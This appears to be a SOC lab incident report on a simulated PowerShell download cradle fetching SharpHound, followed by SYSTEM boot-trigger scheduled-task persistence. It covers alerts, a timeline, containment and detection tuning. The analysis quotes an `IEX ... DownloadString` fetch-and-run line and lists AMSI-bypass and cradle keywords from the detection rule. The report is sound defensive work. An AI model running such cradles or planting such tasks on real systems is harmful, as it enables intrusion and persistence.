# IR-2026-002 — PowerShell download cradle followed by scheduled-task persistence

> **LAB SIMULATION** — Two lab runs on `vm-soclab-win01`: an Atomic T1059.001
> download cradle, then an Atomic T1053.005 scheduled task. They were executed
> as **separate tests 5.5 minutes apart**, not as one continuous intrusion; this
> report reads them as a chain because that is what the telemetry looks like,
> and says so explicitly.

| Field | Value |
|---|---|
| **Report ID** | IR-2026-002 |
| **Alerts / rules** | R2 — 4104 suspicious script block (threshold 3 / 5 min per host); Q6 hunting query (no rule) |
| **Detection source** | Elastic Security 8.17, index `winlogbeat-*` |
| **Severity** | Medium → **High** |
| **Analyst** | Nguyen Anh Duc (Tier 1) |
| **Date** | 2026-12-06 |
| **Status** | Closed — escalated to Tier 2 |

---

## 1. Alert summary

R2 fired at `11:04:30Z`: `powershell.exe` executed an `IEX (New-Object
Net.Webclient).DownloadString(...)` cradle. Five and a half minutes later, event
`4698` shows a scheduled task `\T1053_005_OnStartup` created to run
`cmd.exe /c calc.exe` as **SYSTEM** with a boot trigger, plus a second task
`\T1053_005_OnLogon` under `labuser`.

Stage 1 is execution. Stage 2 is persistence. Together they are the shape of a
real intrusion, even though the lab produced them as two separate tests.

## 2. Initial alert

```
Rule:        SOCLAB R2 - PowerShell 4104 threshold
Type:        threshold (3 matching events / 5 min, grouped by host.name)
Severity:    High
Time:        2026-12-06 11:04:30Z
Entity:      host=vm-soclab-win01
Query:       winlog.event_id:"4104" and message:("DownloadString" or "IEX"
             or "FromBase64String" or "amsiInitFailed")
```

## 3. Evidence and queries

| # | Query | Purpose | Result |
|---|---|---|---|
| 1 | Q2 (4104 keywords) | confirm the cradle | 11 events; primary block `11:04:30.300Z` contains `IEX (New-Object Net.Webclient).DownloadString('.../SharpHound.ps1')` |
| 2 | Q2 noise check | separate the signal | 10 further blocks are obfuscated SharpHound stages — same tool, different payload part |
| 3 | Sysmon 1 (parent `powershell.exe`) | who launched it | `powershell.exe -enc ...` from `C:\Windows\System32\WindowsPowerShell\v1.0` |
| 4 | Q6 (4698) | persistence | 2 tasks, both at `11:10:04.8–.9Z` |
| 5 | Sysmon 1 (`schtasks.exe`) | task creation chain | 4 events, parent `powershell.exe`, user `labuser` |
| 6 | 4699 | cleanup | tasks deleted after evidence capture |

The task XML is the evidence that matters:

| Task | Run-as | Trigger | Action |
|---|---|---|---|
| `\T1053_005_OnStartup` | `S-1-5-18` (SYSTEM) | BootTrigger | `cmd.exe /c calc.exe` |
| `\T1053_005_OnLogon` | `VM-SOCLAB-WIN01\labuser` | LogonTrigger | test payload |

A boot-triggered task running as SYSTEM, created by a user session, from an
action in `C:\Windows\System32`, is not normal administration.

## 4. Timeline

| Time (UTC) | Event | Source | Evidence |
|---|---|---|---|
| 11:04:30.300 | 4104: `IEX ... DownloadString('...SharpHound.ps1')` | PowerShell | Q2 |
| 11:04:30–11:04:33 | 10 further obfuscated 4104 blocks | PowerShell | Q2 |
| 11:04:30 | Sysmon 1: `powershell.exe` spawn (parent `explorer.exe`) | Sysmon | Q2 |
| 11:10:04.866 | 4698 `\T1053_005_OnLogon` (labuser, LogonTrigger) | Security | Q6 |
| 11:10:04.907 | 4698 `\T1053_005_OnStartup` (SYSTEM, BootTrigger) | Security | Q6 |
| 11:10:05 | 4 × Sysmon 1 `schtasks.exe /create` | Sysmon | Q6 |
| 11:12 | 4699 × 2 — tasks deleted after capture | Security | Q6 |

Gap between execution and persistence: **5 min 34 s** — short enough that an
analyst working the R2 alert would still be in the same session when the tasks
appear.

## 5. Analysis

**Supported**

- A download cradle executed on the host; the script text is captured, not
  inferred.
- Within six minutes, two scheduled tasks were created, one as SYSTEM with a
  boot trigger.
- The creator was the same user session that ran PowerShell (`labuser`), not a
  deployment service.

**Not supported**

- That the cradle's payload is what created the tasks. The lab ran them as
  separate tests; in a real chain the parent of `schtasks.exe` would still be
  PowerShell, which is why the timeline reads as one story — but causality is
  assumed, not proven.

**Assessment**

Execution plus SYSTEM persistence is a High-severity combination regardless of
payload. If the tasks had survived a reboot, the host would re-infect itself.

## 6. Decision and containment

| Option | Considered | Chosen | Rationale |
|---|---|---|---|
| Disable + delete tasks | yes | **yes** | removes persistence, keeps XML as evidence |
| Isolate host | yes | **yes (recommended)** | execution + persistence justifies isolation in production |
| Kill PowerShell session | yes | yes | initiated from the cradle process tree |
| Block payload URL | yes | yes (recommended) | domain from the 4104 text |
| Reset labuser password | yes | no | no credential theft observed |

In the lab, tasks were exported and deleted; isolation was documented as the
production action, not performed.

## 7. Severity and escalation

| Factor | Assessment |
|---|---|
| Execution | confirmed (4104 with command text) |
| Persistence | confirmed (SYSTEM + BootTrigger) |
| Privilege | SYSTEM task action |
| Lateral movement | none observed |
| Final severity | **High** |
| Escalation | Tier 2 immediately; IR on-call if the task survives a reboot |

## 8. Detection improvement

| Finding | Change |
|---|---|
| R2 fired **48 times for 8 incidents** | retuned to threshold 3 blocks / 5 min per host → **14 alerts** on the same 24 h |
| Stage 2 has **no rule** (Q6 is hunting only) | documented as a deliberate choice; a rule is justified only when the same task pattern appears across several hosts |
| `winlog.event_data.ScriptBlockText` is keyword with `ignore_above: 1024` | rule queries `message`; long blocks are otherwise unsearchable |
| Task deleted immediately after creation (4699) | add a hunting pivot: 4698 followed by 4699 within 10 minutes is a strong signal of staging cleanup |

The honest summary: this chain would have been caught at **stage 1 only**. If
the cradle had been silent (no keyword), nothing would have alerted until the
analyst ran Q6 by hand.

---

## Appendix

- Traces: `campaign-2026-12-05/trace/R2-*.md` (2 files)
- Screenshots: `screenshots/11-s2-01-overview.png` … `05-investigation.png`,
  `12-s5-01-overview.png` … `05-investigation.png`
- Rule export: `W1-03/r2.json` (threshold), `W1-03/r5.json`
- Related: IR-2026-003 (brute force → logon)
